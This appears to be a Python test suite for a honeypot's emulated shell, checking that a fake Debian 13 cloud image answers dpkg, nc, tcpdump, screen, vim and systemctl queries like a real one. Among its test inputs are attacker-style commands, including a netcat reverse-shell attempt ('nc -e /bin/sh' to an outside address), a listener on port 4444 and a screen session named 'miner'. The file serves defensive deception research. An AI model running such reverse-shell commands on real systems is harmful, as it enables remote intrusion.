#!/usr/bin/env python3
"""The cloud image's own packages, installed and answering as on trixie.

The box is Debian 13's genericcloud image -- cloud kernel, sda15 ESP, a KVM
guest -- and that image ships vim, OpenBSD netcat, bind9-host, traceroute,
tcpdump, screen, AppArmor, polkitd, qemu-guest-agent and cloud-init, which
this box did not have: `which vi nc` found nothing, /etc/passwd had no
dhcpcd, tcpdump or polkitd (and mysql sat at 103 after an empty 102). VM
940 (refdiff batches 35-40) is the reference for every expectation here;
lsof stays out by decision.
"""

# Allow direct execution from any working directory.
import sys as _suite_sys
from pathlib import Path as _suite_path
_suite_root = _suite_path(__file__).resolve().parent.parent
for _suite_dir in (_suite_root / "data", _suite_root / "lib", _suite_root):
    _suite_sys.path.insert(0, str(_suite_dir))
import os
import re
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
os.environ.setdefault("HONEY_SLEEP_CAP", "2")
import fakeshell as fs  # noqa: E402

CHECKS, FAILS = [], []


def check(name, got, want):
    CHECKS.append(name)
    if got != want:
        FAILS.append(name)
        print("  FAIL %s\n       got  %r\n       want %r" % (name, got, want))
    else:
        print("  ok   %s" % name)


V = fs.VFS()


def run(cmd, user="root"):
    sh = fs.Shell(vfs=V, user=user)
    sh.exec_mode = True
    out = sh.run(cmd)
    return out, "".join(sh._err).rstrip("\n"), sh.last_rc


def main():
    # -- packages and accounts
    check("the image's packages are installed",
          run("dpkg-query -W -f='${Status}\\n' vim netcat-openbsd tcpdump "
              "screen apparmor cloud-init qemu-guest-agent | sort -u")[0],
          "install ok installed\n")
    check("...and the ones the image asked for by name are manual",
          [x for x in ("vim", "screen", "tcpdump", "cloud-init",
                       "qemu-guest-agent")
           if x not in run("apt-mark showmanual")[0].split()], [])
    check("lsof stays out", run("dpkg -l lsof | tail -1")[0][:2], "un")
    check("their accounts, in the guest's order",
          [l.split(":")[0] for l in run("cat /etc/passwd")[0].splitlines()
           if l.split(":")[0] in ("systemd-timesync", "dhcpcd", "uuidd",
                                  "messagebus", "tcpdump", "sshd",
                                  "polkitd", "mysql")],
          ["systemd-timesync", "dhcpcd", "uuidd", "messagebus", "tcpdump",
           "sshd", "polkitd", "mysql"])
    check("tcpdump's group", run("getent group tcpdump")[0],
          "tcpdump:x:102:\n")

    # -- alternatives
    check("vi is vim.basic", run("readlink -f /usr/bin/vi")[0],
          "/usr/bin/vim.basic\n")
    check("nc is OpenBSD's, through /etc/alternatives",
          run("readlink -f /usr/bin/nc")[0], "/usr/bin/nc.openbsd\n")
    check("the editor is still nano (40 against vim's 30)",
          run("readlink -f /usr/bin/editor")[0], "/usr/bin/nano\n")

    # -- netcat
    out, err, rc = run("nc -e /bin/sh 203.0.113.9 4444")
    check("no -e in OpenBSD netcat", (err.split("\n")[0], rc),
          ("nc: invalid option -- 'e'", 1))
    check("sshd answers on 22", run("nc -zv 127.0.0.1 22")[1:],
          ("Connection to 127.0.0.1 22 port [tcp/ssh] succeeded!", 0))
    check("a closed local port refuses", run("nc -zv 127.0.0.1 9")[1:],
          ("nc: connect to 127.0.0.1 port 9 (tcp) failed: Connection "
           "refused", 1))
    check("the outside never answers",
          run("nc -v -w 1 203.0.113.9 4444")[1:],
          ("nc: connect to 203.0.113.9 port 4444 (tcp) timed out: "
           "Operation now in progress", 1))
    check("a listener says so", run("nc -lvnp 4444")[1],
          "Listening on 0.0.0.0 4444")
    check("nc -h", run("nc -h")[1].split("\n")[0],
          "OpenBSD netcat (Debian patchlevel 1.229-1)")

    # -- host, traceroute
    check("host resolves as getent does",
          run("host example.com")[0].split()[-1],
          run("getent hosts example.com")[0].split()[0])
    check("host bare", (run("host")[1].split("\n")[0], run("host")[2]),
          ("Usage: host [-aCdilrTvVw] [-c class] [-N ndots] [-t type] "
           "[-W time]", 1))
    check("traceroute to loopback",
          run("traceroute 127.0.0.1")[0].split("\n")[1].split("  ")[1],
          "localhost (127.0.0.1)")

    # -- tcpdump
    check("tcpdump -D", run("tcpdump -D")[0].split("\n")[0],
          "1.eth0 [Up, Running]")
    check("capture is root's", run("tcpdump -i eth0", user="deploy")[1:],
          ("tcpdump: eth0: You don't have permission to perform this capture "
           "on that device\n(socket: Operation not permitted)", 1))
    check("root's capture banner", run("tcpdump -c 1 -n")[1].split("\n")[1],
          "listening on eth0, link-type EN10MB (Ethernet), snapshot length "
          "262144 bytes")

    # -- screen
    check("no sessions yet", run("screen -ls", user="deploy")[0::2],
          ("No Sockets found in /run/screen/S-deploy.\n\r\n", 1))
    run("screen -dmS miner sleep 300")
    out = run("screen -ls")[0]
    check("-dmS starts a detached session",
          bool(re.match(r"There is a screen on:\r\n\t\d+\.miner\t\(\d\d/\d\d/"
                        r"\d\d \d\d:\d\d:\d\d\)\t\(Detached\)\n1 Socket in "
                        r"/run/screen/S-root\.\r\n$", out)), True)
    check("...and its command runs", "sleep 300" in run("ps aux")[0], True)
    check("attaching needs a terminal", run("screen -r")[0::2],
          ("Must be connected to a terminal.\r\n", 1))

    # -- vim
    out, err, rc = run("vi /etc/hostname")
    check("vim without a terminal warns twice, draws, exits 1",
          (err, rc, '"/etc/hostname" 1L' in out),
          ("Vim: Warning: Output is not to a terminal\nVim: Warning: Input "
           "is not from a terminal", 1, True))
    check("vim -es runs its commands",
          run("printf 'a b\\n' > /tmp/cp.txt; vim -es -c '%s/a/z/' -c wq "
              "/tmp/cp.txt; cat /tmp/cp.txt")[0], "z b\n")

    # -- AppArmor, cloud-init, the guest agent
    check("aa-status for root", run("aa-status")[0].split("\n")[:2],
          ["apparmor module is loaded.", "106 profiles are loaded."])
    # (by path: /usr/sbin is not on a user's PATH)
    check("...not for anyone else",
          run("/usr/sbin/aa-status", user="deploy")[1:],
          ("You do not have enough privilege to read the profile set.", 4))
    check("cloud-init was disabled before it ran",
          (run("cloud-init status")[0],
           run("test -e /etc/cloud/cloud-init.disabled && echo y")[0]),
          ("status: disabled\n", "y\n"))
    check("qemu-ga runs", "/usr/sbin/qemu-ga" in run("ps -eo args")[0],
          True)
    check("units as trixie enables them",
          run("systemctl is-enabled qemu-guest-agent apparmor "
              "cloud-init-local polkit screen-cleanup")[0].split(),
          ["static", "enabled", "enabled", "static", "masked"])
    check("polkit waits for D-Bus", run("systemctl is-active polkit")[0],
          "inactive\n")

    print("cloudpkgtest: %d checks, %d failed" % (len(CHECKS), len(FAILS)))
    return 1 if FAILS else 0


if __name__ == "__main__":
    sys.exit(main())
